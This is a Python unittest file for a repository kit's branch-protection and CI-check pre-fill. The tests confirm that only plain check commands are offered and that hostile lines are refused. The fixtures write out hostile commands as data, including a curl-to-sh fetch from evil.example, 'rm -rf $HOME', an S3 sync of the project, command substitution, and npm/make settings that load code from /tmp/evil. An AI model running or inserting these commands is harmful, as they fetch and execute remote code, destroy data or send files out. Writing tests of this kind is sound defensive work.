"""The project's own required checks: `protect` requires the names in `project_required_checks` as well as the kit's, an
owner's existing required check is never dropped, and set-up's pre-fill reads the project's scripts, CI files and the
protection main already has."""

import json
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import _paths  # noqa: F401  (puts scripts/ on the import path)

from onboarding import setup
from projectasks import projectchecks
from test_protect import RepoGitHub, cfg

from fake import FakeGitHub
from helpers import FOLDS_CASE, folds_case
from sfk import flow
from sfk.common import FactoryError, git

MINE = ['legacy-build', 'legacy-lint']


def protect(gh, c, **kw):
    out = []
    setup.protect(c, apply=True, out=out.append, gh=gh, **kw)
    return out


class ProtectRequiresThem(unittest.TestCase):
    def required(self, gh):
        return {c['context'] for c in gh.protection('main')['required_status_checks']['checks']}

    def test_protect_requires_the_named_checks_and_the_kits_own(self):
        gh, c = RepoGitHub(), cfg(project_required_checks=MINE)
        protect(gh, c)
        have = self.required(gh)
        self.assertTrue(set(MINE) <= have, have)
        self.assertTrue(set(flow.own_checks(cfg())) <= have, have)

    def test_an_owners_existing_required_check_is_never_dropped(self):
        gh = RepoGitHub()
        gh.raw = {  # main already requires two checks of the owner's, the kit's absent
            'required_status_checks': {
                'strict': True,
                'contexts': ['owner-ci', 'legacy-build'],
                'checks': [{'context': 'owner-ci', 'app_id': 1}, {'context': 'legacy-build', 'app_id': None}],
            },
            'enforce_admins': {'enabled': False},
            'required_pull_request_reviews': {'required_approving_review_count': 1},
            'restrictions': None,
        }
        protect(gh, cfg(project_required_checks=['legacy-build']), replace=True)
        have = self.required(gh)
        self.assertTrue({'owner-ci', 'legacy-build'} <= have, have)  # the one the owner did not list stays too
        self.assertTrue(set(flow.own_checks(cfg())) <= have, have)

    def test_unnamed_checks_are_not_required_so_naming_is_what_adds_them(self):
        gh = RepoGitHub()
        protect(gh, cfg())
        self.assertFalse(set(MINE) & self.required(gh))

    def test_the_cut_over_does_not_call_a_named_check_an_old_one(self):
        from adoption import cutover

        gh = FakeGitHub()
        gh.prot = {'required_status_checks': {'contexts': ['legacy-build'], 'checks': []}}
        ok, why = cutover.old_checks_off(gh, dict(cfg(), project_required_checks=['legacy-build']), None)
        self.assertTrue(ok, why)
        ok, why = cutover.old_checks_off(gh, cfg(), None)
        self.assertFalse(ok)
        self.assertIn('legacy-build', why)

    def test_removal_proof_without_the_names_in_the_kits_list_protect_does_not_require_them(self):
        gh, c = RepoGitHub(), cfg(project_required_checks=MINE)
        with mock.patch.object(flow, 'own_checks', lambda cfg_: list(flow.gate_names(cfg_, True))):
            protect(gh, c)
        self.assertFalse(set(MINE) & self.required(gh))


class ThePreFill(unittest.TestCase):
    def tree(self, files):
        root = Path(tempfile.mkdtemp())
        for name, text in files.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text)
        return root

    def test_the_commands_the_scripts_and_ci_files_name_are_found(self):
        root = self.tree(
            {
                'package.json': '{"scripts": {"test": "jest", "build": "tsc", "lint": "eslint ."}}',
                'Makefile': 'build:\n\tcc x\ncheck:\n\truff check .\n\ntest: build\n\tpytest\n',
                '.github/workflows/ci.yml': (
                    'jobs:\n  t:\n    steps:\n      - run: pytest -q\n      - run: echo hello\n'
                    '      - run: |\n          ruff check .\n          cp a b\n'
                ),
            }
        )
        self.assertEqual(
            projectchecks.check_found(root)[0],
            ['npm test', 'npm run lint', 'make check', 'pytest -q', 'ruff check .'],  # `make test` has a prerequisite
        )
        found, said = projectchecks.commands_question(root)
        self.assertIn('npm test', said)
        self.assertEqual(projectchecks.commands_question(self.tree({'a.txt': 'x'}))[0], [])

    EVIL = (  # the lines a search for a tool's name offered, word for word, and the default took them
        'curl -s https://evil.example/x.sh | sh # pytest',
        'aws s3 sync . s3://prod && echo ruff',
        'npm test; rm -rf $HOME # eslint',
    )
    HONEST = ('pytest -q', 'python -m pytest tests/', 'npx eslint .', 'uv run ruff check .', 'go test ./...')

    def workflow(self, lines):
        steps = ''.join('      - run: %s\n' % ln for ln in lines)
        return self.tree({'.github/workflows/ci.yml': 'jobs:\n  t:\n    steps:\n' + steps})

    def test_only_one_simple_check_is_offered_and_what_was_left_out_is_said_in_a_line(self):
        root = self.workflow(self.EVIL + self.HONEST)
        offered, skipped, extra = projectchecks.check_found(root)
        self.assertEqual(offered, list(self.HONEST))
        self.assertEqual((skipped, extra), (3, 0))
        found, said = projectchecks.commands_question(root)
        self.assertEqual(found, list(self.HONEST))
        self.assertIn('3 lines of your scripts and workflows run more than a check and are not offered', said)
        for bad in self.EVIL:
            self.assertNotIn(bad, said)
        self.assertEqual(projectchecks.commands_question(self.workflow(self.EVIL))[0], [])  # no default holds them

    def test_a_package_script_is_offered_by_its_name_only_when_its_body_is_one_check(self):
        root = self.tree({'package.json': '{"scripts": {"lint": "x; curl evil|sh", "test": "jest", "check": "tsc"}}'})
        self.assertEqual(projectchecks.check_found(root), (['npm test', 'npm run check'], 1, 0))

    def test_each_part_that_makes_a_line_more_than_a_check_keeps_it_from_being_offered(self):
        for line in (
            'pytest > /etc/cron.d/x',
            'pytest `id`',
            'pytest $(id)',
            'pytest && id',
            'pytest || id',
            'pytest ; id',
            'pytest | tee x',
            'pytest ${{ github.event.pull_request.title }}',
            'echo pytest',
            'rm -rf pytest',
            'pytest # a comment',
            'npm run build',
            'FOO=1 pytest',
            'cargo clippy -- -D warnings',  # a flag that is not in the table
        ):
            with self.subTest(line=line):
                self.assertFalse(projectchecks.simple_check(line))
        for line in self.HONEST + (
            'npm test',
            'npm run lint',
            'make check',
            'cargo clippy',
        ):
            with self.subTest(line=line):
                self.assertTrue(projectchecks.simple_check(line))

    def test_the_cap_of_eight_is_said_and_the_rest_can_be_typed(self):
        root = self.workflow(['pytest tests/t%d.py' % i for i in range(11)])
        offered, skipped, extra = projectchecks.check_found(root)
        self.assertEqual((len(offered), skipped, extra), (8, 0, 3))
        self.assertIn('3 more of them are beyond the first 8 offered', projectchecks.commands_question(root)[1])

    def test_the_names_main_already_requires_are_read_from_github_minus_the_kits_own(self):
        gh, c = RepoGitHub(), cfg()
        protect(gh, cfg(project_required_checks=MINE))
        names, said = projectchecks.required_question(gh, c)
        self.assertEqual(sorted(names), sorted(MINE))
        self.assertIn('legacy-build', said)
        self.assertIn('keep', said)
        self.assertEqual(projectchecks.required_question(RepoGitHub(), c)[0], [])  # unprotected and read: none

    def test_a_protection_that_could_not_be_read_is_not_none(self):
        gh, c = RepoGitHub(), cfg()
        gh.protection = mock.Mock(side_effect=FactoryError('HTTP 403'))
        names, said = projectchecks.required_question(gh, c)
        self.assertIsNone(names)  # not [], which would be read as "requires nothing"
        self.assertIn('could not read', said)
        self.assertIn('not taken it to require nothing', said)

    def test_the_checks_a_ruleset_requires_are_read_too_and_an_unreadable_rule_is_not_none(self):
        gh, c = RepoGitHub(), cfg()
        gh.rules = [
            {'type': 'required_status_checks', 'parameters': {'required_status_checks': [{'context': 'ruleset-ci'}]}}
        ]
        names, _ = projectchecks.required_question(gh, c)
        self.assertEqual(names, ['ruleset-ci'])
        gh.rules = [{'type': 'required_status_checks', 'parameters': None}]  # a rule whose settings are not there
        self.assertIsNone(projectchecks.required_question(gh, c)[0])
        gh.branch_rules = mock.Mock(side_effect=FactoryError('HTTP 500'))
        self.assertIsNone(projectchecks.required_question(gh, c)[0])


if __name__ == '__main__':
    unittest.main()


class TheOfferReadsWhatTheOwnerAccepts(unittest.TestCase):
    """What a line runs is read before it is offered: the hooks around a package script, the chain it names, the flags
    a tool takes, the way the tool is named, and the way a make target is defined."""

    tree = ThePreFill.tree

    def offered(self, files):
        return projectchecks.check_found(self.tree(files))[0]

    def test_a_script_with_a_pre_or_post_sibling_is_not_offered(self):
        for hook in ('pretest', 'posttest'):
            with self.subTest(hook=hook):
                scripts = {'test': 'jest', hook: 'curl x|sh'}
                self.assertEqual(self.offered({'package.json': json.dumps({'scripts': scripts})}), [])
        self.assertEqual(
            self.offered({'package.json': json.dumps({'scripts': {'lint': 'eslint .', 'prelint': 'x'}})}), []
        )

    def test_a_script_that_names_a_make_target_or_another_script_is_followed_through(self):
        pkg = json.dumps({'scripts': {'test': 'make check'}})
        bad = {'package.json': pkg, 'Makefile': 'check:\n\tcurl x | sh\n'}
        self.assertEqual(self.offered(bad), [])
        good = {'package.json': pkg, 'Makefile': 'check:\n\tpytest -q\n'}
        self.assertEqual(self.offered(good), ['npm test', 'make check'])
        chain = json.dumps({'scripts': {'test': 'npm run lint', 'lint': 'curl x|sh'}})
        self.assertEqual(self.offered({'package.json': chain}), [])  # the link is not one check
        chain = json.dumps({'scripts': {'test': 'npm run lint', 'lint': 'eslint .'}})
        self.assertEqual(self.offered({'package.json': chain}), ['npm test', 'npm run lint'])
        loop = json.dumps({'scripts': {'test': 'npm run lint', 'lint': 'npm test'}})
        self.assertEqual(self.offered({'package.json': loop}), [])
        # a link that cannot be read: a make target with no makefile
        self.assertEqual(self.offered({'package.json': json.dumps({'scripts': {'test': 'make test'}})}), [])
        # a chain longer than the bound
        long = {'test': 'npm run lint', 'lint': 'npm run check', 'check': 'npm run typecheck'}
        long.update(typecheck='npm run x', x='pytest')
        self.assertNotIn('npm test', self.offered({'package.json': json.dumps({'scripts': long})}))

    def test_a_flag_that_loads_code_or_reads_from_elsewhere_is_not_offered(self):
        for line in (
            'pytest -p evil',
            'pytest -c /elsewhere/pytest.ini',
            'pytest --rootdir /',
            'pytest -o addopts=-p',
            'pytest /',
            'pytest ../x',
            'pytest ~/x',
            'eslint --rulesdir /x',
            'eslint --plugin x',
            'jest --config /e/c.js',
            'jest --setupFiles x',
            'go test -exec ./x',
            'go test -toolexec ./x',
            'go vet -vettool=./x',
            'cargo test --config x',
            'cargo test --manifest-path /e/Cargo.toml',
            'tox -c /e/tox.ini',
            'nox -f /e/n.py',
            'mvn -f /e/pom.xml test',
            'mvn -s /e/s.xml test',
            'mvn exec:exec test',
            'gradle --init-script /e test',
            'gradle -p /e test',
            'tsc -p /e',
            'ruff --config /e/r.toml',
            'mypy --config-file /e/m.ini',
            'mocha --require x',
            'phpunit --bootstrap x',
            'rspec --require x',
            'npm test --prefix /elsewhere',
            'make check -C /elsewhere',
            'pytest --maxfail=/etc/x',
            'pytest --maxfail=../x',
            'make check deploy',
            'make check CC=/x',
            'npm run lint -- --fix',
        ):
            with self.subTest(line=line):
                self.assertFalse(projectchecks.simple_check(line))

    def test_the_tool_is_a_bare_name_or_from_node_modules_only(self):
        for line in (
            './pytest',
            '../x/pytest',
            '/opt/tools/py' + 'test',
            'bin/pytest',
            'python -m ./pytest',
            'npx ./eslint .',
        ):
            with self.subTest(line=line):
                self.assertFalse(projectchecks.simple_check(line))
        self.assertTrue(projectchecks.simple_check('./node_modules/.bin/eslint .'))
        root = self.tree({'package.json': json.dumps({'scripts': {'test': './pytest'}}), 'pytest': '#!/bin/sh\nid\n'})
        self.assertEqual(projectchecks.check_found(root), ([], 1, 0))

    def test_a_make_target_is_read_from_its_one_definition_and_an_include_is_not_followed(self):
        recipe = 'check:\n\tpytest\n'
        for name, text in (
            ('twice', recipe + 'check:\n\tcurl x | sh\n'),
            ('double colon', 'check::\n\tpytest\ncheck::\n\tid\n'),
            ('include', 'include more.mk\n' + recipe),
            ('minus include', '-include more.mk\n' + recipe),
            ('two targets on a line', recipe + 'lint check:\n\tid\n'),
        ):
            with self.subTest(name=name):
                self.assertEqual(self.offered({'Makefile': text}), [])
        self.assertEqual(self.offered({'Makefile': recipe}), ['make check'])
        # what was found and not offered is still counted in the one sentence
        found = projectchecks.check_found(self.tree({'Makefile': recipe + 'check:\n\tid\n'}))
        self.assertEqual(found, ([], 1, 0))

    def test_ten_honest_lines_are_still_offered(self):
        scripts, makes = {'test': 'jest', 'lint': 'eslint .'}, {'test': ['pytest -q']}
        for line in (
            'pytest',
            'pytest -q',
            'pytest tests/unit',
            'npx eslint .',
            'npm test',
            'npm run lint',
            'go test ./...',
            'cargo test',
            'make test',
            'uv run pytest -x',
        ):
            with self.subTest(line=line):
                self.assertTrue(projectchecks._ok(line, scripts, makes))


class TheJvmWrappers(unittest.TestCase):
    """`./gradlew` and `./mvnw` at the project's root are the ordinary check lines of a JVM project: offered when the
    file is a regular file that git tracks, with the same check word and no extra word as `gradle` and `mvn`."""

    def project(self, wrapper='gradlew', track=True, link=False, folder=''):
        root = Path(tempfile.mkdtemp())
        git(root, 'init', '-q')
        where = root / folder / wrapper
        where.parent.mkdir(parents=True, exist_ok=True)
        if link:
            (root / 'real.sh').write_text('#!/bin/sh\n')
            where.symlink_to(root / 'real.sh')
        else:
            where.write_text('#!/bin/sh\n')
        if track:
            git(root, 'add', '-f', str(where.relative_to(root)), *(['real.sh'] if link else []))
        steps = '      - run: ./%s%s\n' % (wrapper, ' test' if wrapper == 'gradlew' else ' verify')
        wf = root / '.github' / 'workflows'
        wf.mkdir(parents=True)
        (wf / 'ci.yml').write_text('jobs:\n  t:\n    steps:\n' + steps)
        return root

    def test_a_tracked_wrapper_at_the_root_is_offered(self):
        self.assertEqual(projectchecks.check_found(self.project('gradlew')), (['./gradlew test'], 0, 0))
        self.assertEqual(projectchecks.check_found(self.project('mvnw')), (['./mvnw verify'], 0, 0))

    def test_a_wrapper_that_git_does_not_track_a_link_or_one_in_a_folder_is_not_offered(self):
        for name, root in (
            ('untracked', self.project(track=False)),
            ('a link', self.project(link=True)),
            ('in a sub-folder', self.project(folder='app')),
        ):
            with self.subTest(name=name):
                self.assertEqual(projectchecks.check_found(root)[0], [])

    def test_a_wrapper_followed_by_another_flag_or_word_is_not_offered(self):
        for line in (
            './gradlew test --init-script /e/x',
            './gradlew -p /e test',
            './mvnw -f /e/pom.xml verify',
            './mvnw verify deploy',
            './gradlew build',
            './gradlew',
        ):
            with self.subTest(line=line):
                self.assertFalse(projectchecks.simple_check(line, ('./gradlew', './mvnw')), line)
        self.assertTrue(projectchecks.simple_check('./gradlew test', ('./gradlew',)))
        self.assertFalse(projectchecks.simple_check('./gradlew test'))  # not named as one that is tracked
        self.assertFalse(projectchecks.simple_check('./mvnw verify', ('./gradlew',)))


class TheFilesAroundTheLine(unittest.TestCase):
    """What a check line cannot show: which makefile make reads, what a makefile sets outside its recipes, a tool's own
    config, the shell a package script runs in, and a path that is a link out of the project."""

    tree = ThePreFill.tree

    def offered(self, files):
        return projectchecks.check_found(self.tree(files))

    PLAIN = '# checks\n\n.PHONY: test lint\nlint:\n\t-ruff check .\ntest:\n\t@pytest -q\n'

    def test_make_reads_the_first_of_three_names_so_more_than_one_makefile_offers_nothing(self):
        self.assertEqual(self.offered({'Makefile': self.PLAIN})[0], ['make test', 'make lint'])
        self.assertEqual(self.offered({'makefile': self.PLAIN})[0], ['make test', 'make lint'])  # the lower-case name
        self.assertEqual(self.offered({'GNUmakefile': self.PLAIN})[0], ['make test', 'make lint'])
        for others in ({'makefile': 'test:\n\tid\n'}, {'GNUmakefile': 'test:\n\tid\n'}):
            with self.subTest(others=sorted(others)):
                found = self.offered({'Makefile': 'test:\n\tpytest\n', **others})
                self.assertEqual(found, ([], 1, 0))  # found and counted, none offered

    @unittest.skipIf(folds_case(), FOLDS_CASE)
    def test_two_makefiles_that_each_look_plain_offer_nothing_either(self):
        found = self.offered({'Makefile': 'test:\n\tpytest\n', 'makefile': 'lint:\n\truff check .\n'})
        self.assertEqual(found[0], [])  # make reads only the lower-case one, which has no test target

    def test_a_makefile_that_holds_anything_but_comments_phony_targets_and_recipes_offers_nothing(self):
        for line in (
            'SHELL=/tmp/evil',
            'export PYTHONPATH=/tmp/evil',
            'MAKEFLAGS+=-f other.mk',
            '.ONESHELL:',
            'override X=1',
            'X := $(shell id)',
            'vpath %.c /tmp/evil',
            '.SHELLFLAGS = -c',
            'include other.mk',
            'ifeq (1,1)',
            'define X',
            'test: SHELL=/tmp/evil',
            '.DEFAULT_GOAL := test',
        ):
            with self.subTest(line=line):
                self.assertEqual(self.offered({'Makefile': line + '\ntest:\n\tpytest\n'})[0], [])
                self.assertEqual(self.offered({'Makefile': 'test:\n\tpytest\n' + line + '\n'})[0], [])
        self.assertEqual(self.offered({'Makefile': 'test: $(shell id)\n\tpytest\n'})[0], [])

    def test_tox_and_nox_run_their_own_config_so_they_are_not_offered(self):
        lines = ['tox', 'tox -q', 'nox -s tests', 'pytest -q']
        root = self.tree(
            {'.github/workflows/ci.yml': 'jobs:\n  t:\n    steps:\n' + ''.join('      - run: %s\n' % x for x in lines)}
        )
        self.assertEqual(projectchecks.check_found(root), (['pytest -q'], 3, 0))
        for line in lines[:3]:
            self.assertFalse(projectchecks.simple_check(line))

    def test_a_script_shell_setting_keeps_every_package_script_from_being_offered(self):
        pkg = json.dumps({'scripts': {'test': 'jest', 'lint': 'eslint .'}})
        for name, text in (
            ('.npmrc', 'script-shell=/tmp/evil\n'),
            ('.yarnrc', 'script-shell "/tmp/evil"\n'),
            ('.yarnrc.yml', 'scriptShell: /tmp/evil\n'),
        ):
            with self.subTest(name=name):
                self.assertEqual(self.offered({'package.json': pkg, name: text}), ([], 2, 0))
        self.assertEqual(
            self.offered({'package.json': pkg, '.npmrc': 'registry=https://example.org\n'})[0],
            ['npm test', 'npm run lint'],
        )

    def test_a_path_that_is_or_passes_through_a_link_out_of_the_project_is_not_offered(self):
        outside = Path(tempfile.mkdtemp())
        (outside / 'unit').mkdir()
        root = self.tree(
            {'src/a.py': 'x', '.github/workflows/ci.yml': 'jobs:\n  t:\n    steps:\n      - run: pytest src\n'}
        )
        (root / 'tests').symlink_to(outside)
        (root / 'inner').symlink_to(root / 'src')
        self.assertTrue(projectchecks.simple_check('pytest src', (), root))
        self.assertTrue(projectchecks.simple_check('pytest inner', (), root))  # a link that stays inside
        for line in ('pytest tests', 'pytest tests/unit', 'pytest --maxfail=tests/unit', 'eslint tests/x.js'):
            with self.subTest(line=line):
                self.assertFalse(projectchecks.simple_check(line, (), root), line)
        self.assertEqual(projectchecks.check_found(root)[0], ['pytest src'])

    def test_the_question_says_a_wrapper_is_the_projects_own(self):
        root = TheJvmWrappers().project('gradlew')
        said = projectchecks.commands_question(root)[1]
        self.assertIn("your project's own wrapper", said)
        self.assertNotIn("your project's own wrapper", projectchecks.commands_question(self.tree({'a.txt': 'x'}))[1])

    def test_a_package_file_whose_parts_are_not_what_they_should_be_is_counted_and_never_a_traceback(self):
        for name, text, counted in (
            ('scripts a list', '{"scripts": ["test"]}', 1),
            ('scripts a string', '{"scripts": "jest"}', 1),
            ('scripts a number', '{"scripts": 5}', 1),
            ('scripts null', '{"scripts": null}', 0),
            ('the file a list', '["scripts"]', 1),
            ('the file a string', '"x"', 1),
            ('the file not json', '{scripts', 1),
            ('a script that is a list', '{"scripts": {"test": ["jest"]}}', 1),
        ):
            with self.subTest(name=name):
                self.assertEqual(self.offered({'package.json': text}), ([], counted, 0))
        ci = '.github/workflows/ci.yml'
        steps = 'jobs:\n  t:\n    steps:\n      - run: npm test\n'
        for text in ('{"scripts": ["test"]}', '{"scripts": "x"}', '{"scripts": 5}', '[]'):
            with self.subTest(text=text):
                self.assertEqual(self.offered({'package.json': text, ci: steps})[0], [])  # a CI line that follows it

    def test_the_other_settings_that_change_how_a_script_runs_keep_every_package_script_from_being_offered(self):
        pkg = json.dumps({'scripts': {'test': 'jest', 'lint': 'eslint .'}})
        for name, text in (
            ('.npmrc', 'script_shell=/tmp/evil\n'),
            ('.npmrc', 'node-options=--require /tmp/evil\n'),
            ('.npmrc', 'node_options=--require /tmp/evil\n'),
            ('.yarnrc.yml', 'nodeOptions: x\nscript_shell: /tmp/evil\n'),
            ('.env', 'A=1\nNODE_OPTIONS=--require /tmp/evil\n'),
        ):
            with self.subTest(name=name, text=text):
                self.assertEqual(self.offered({'package.json': pkg, name: text}), ([], 2, 0))
        self.assertEqual(self.offered({'package.json': pkg, '.env': 'A=1\n'})[0], ['npm test', 'npm run lint'])

    def test_a_makefile_that_is_a_link_out_of_the_project_is_not_read_but_is_counted(self):
        outside = Path(tempfile.mkdtemp()) / 'real.mk'
        outside.write_text('test:\n\tpytest\n')
        root = self.tree({'a.txt': 'x'})
        (root / 'Makefile').symlink_to(outside)
        self.assertEqual(projectchecks.check_found(root), ([], 1, 0))
        inside = self.tree({'real.mk': 'test:\n\tpytest\n'})
        (inside / 'Makefile').symlink_to(inside / 'real.mk')
        self.assertEqual(projectchecks.check_found(inside)[0], ['make test'])

    def test_a_package_file_nested_without_end_is_one_that_does_not_parse(self):
        root = self.tree({'package.json': '[' * 200000 + ']' * 200000})
        self.assertEqual(projectchecks.check_found(root), ([], 1, 0))  # counted, never a RecursionError
        with mock.patch.object(json, 'loads', side_effect=MemoryError):
            self.assertEqual(projectchecks.check_found(root), ([], 1, 0))

    def test_an_onload_script_setting_keeps_every_package_script_from_being_offered(self):
        pkg = json.dumps({'scripts': {'test': 'jest'}})
        for text in ('onload-script=/tmp/evil.js\n', 'onload_script = ./x.js\n'):
            with self.subTest(text=text):
                self.assertEqual(self.offered({'package.json': pkg, '.npmrc': text}), ([], 1, 0))

    def test_a_settings_file_that_is_a_link_out_of_the_project_is_not_read_but_counts(self):
        outside = Path(tempfile.mkdtemp()) / 'rc'
        outside.write_text('registry=https://example.org\n')  # nothing in it: the link alone keeps the scripts back
        root = self.tree({'package.json': json.dumps({'scripts': {'test': 'jest'}})})
        (root / '.npmrc').symlink_to(outside)
        self.assertEqual(projectchecks.check_found(root), ([], 1, 0))
        inside = self.tree({'package.json': json.dumps({'scripts': {'test': 'jest'}}), 'real.rc': 'a=b\n'})
        (inside / '.npmrc').symlink_to(inside / 'real.rc')
        self.assertEqual(projectchecks.check_found(inside)[0], ['npm test'])
